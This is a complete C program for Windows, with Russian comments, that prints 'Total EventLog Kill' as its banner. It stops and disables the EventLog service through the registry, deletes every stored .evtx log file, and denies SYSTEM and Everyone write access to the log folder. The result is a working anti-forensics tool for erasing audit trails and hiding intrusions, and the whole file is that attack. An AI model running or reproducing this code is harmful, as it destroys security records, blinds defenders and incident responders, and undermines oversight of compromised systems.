#include <windows.h>
#include <stdio.h>
#include <stdlib.h>

// Установка значения в реестр
BOOL set_reg_dword(HKEY root, const char* subkey, const char* value, DWORD data) {
    HKEY hKey;
    if (RegOpenKeyExA(root, subkey, 0, KEY_SET_VALUE, &hKey) != ERROR_SUCCESS) return FALSE;
    LONG res = RegSetValueExA(hKey, value, 0, REG_DWORD, (const BYTE*)&data, sizeof(data));
    RegCloseKey(hKey);
    return (res == ERROR_SUCCESS);
}

int main(void) {
    printf("[*] Starting Total EventLog Kill...\n");

    // 1. Останавливаем службу EventLog
    printf("[*] Stopping EventLog service...\n");
    system("sc stop EventLog >nul 2>&1");

    // 2. Отключаем службу в реестре (start = 4, Disabled)
    printf("[*] Disabling EventLog service in registry...\n");
    set_reg_dword(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\EventLog", "Start", 4);

    // 3. Сносим существующие логи (опционально, чтобы было чисто)
    printf("[*] Purging existing event logs...\n");
    system("del /F /Q /S C:\\Windows\\System32\\winevt\\Logs\\*.evtx >nul 2>&1");

    // 4. Ломаем права на папку с логами (запрещаем запись)
    //    Используем icacls — запрещаем SYSTEM и всем остальным запись
    printf("[*] Locking log directory permissions...\n");
    system("icacls C:\\Windows\\System32\\winevt\\Logs /deny SYSTEM:(W,D) >nul 2>&1");
    system("icacls C:\\Windows\\System32\\winevt\\Logs /deny Everyone:(W,D) >nul 2>&1");

    printf("[+] Done. EventLog is dead. Reboot to apply registry changes.\n");
    printf("[!] To restore: set Start=2 in registry and run 'sc start EventLog'.\n");
    printf("[*] Press Enter to exit...\n");
    getchar();
    return 0;
}
